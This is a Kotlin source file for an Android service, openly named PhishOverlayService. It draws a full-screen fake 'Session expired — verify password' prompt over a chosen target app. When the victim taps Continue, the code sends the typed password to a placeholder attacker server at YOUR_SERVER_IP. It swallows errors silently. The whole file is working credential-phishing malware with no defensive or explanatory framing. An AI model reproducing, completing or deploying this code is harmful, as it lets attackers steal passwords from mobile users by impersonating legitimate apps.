package com.sync.device

import android.app.Service
import android.content.Intent
import android.graphics.Color
import android.graphics.PixelFormat
import android.os.IBinder
import android.text.InputType
import android.view.WindowManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody

class PhishOverlayService : Service() {

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val target = intent?.getStringExtra("target_pkg") ?: return START_NOT_STICKY
        val wm = getSystemService(WINDOW_SERVICE) as WindowManager

        val view = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.WHITE)
            setPadding(48, 48, 48, 48)
            addView(TextView(this@PhishOverlayService).apply {
                text = "Session expired — verify password"
                textSize = 18f
                setTextColor(Color.BLACK)
            })
            val input = EditText(this@PhishOverlayService).apply {
                hint = "Password"
                inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD
            }
            val btn = Button(this@PhishOverlayService).apply {
                text = "Continue"
            }
            btn.setOnClickListener {
                val pw = input.text.toString()
                Thread {
                    try {
                        val client = OkHttpClient()
                        val req = Request.Builder()
                            .url("http://YOUR_SERVER_IP:5000/captured/$target")
                            .post(pw.toRequestBody("text/plain".toMediaType()))
                            .build()
                        client.newCall(req).execute().use { }
                    } catch (_: Exception) {}
                }.start()
                stopSelf()
            }
            addView(input)
            addView(btn)
        }

        val params = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
            WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
            PixelFormat.TRANSLUCENT
        )
        wm.addView(view, params)
        return START_NOT_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null
}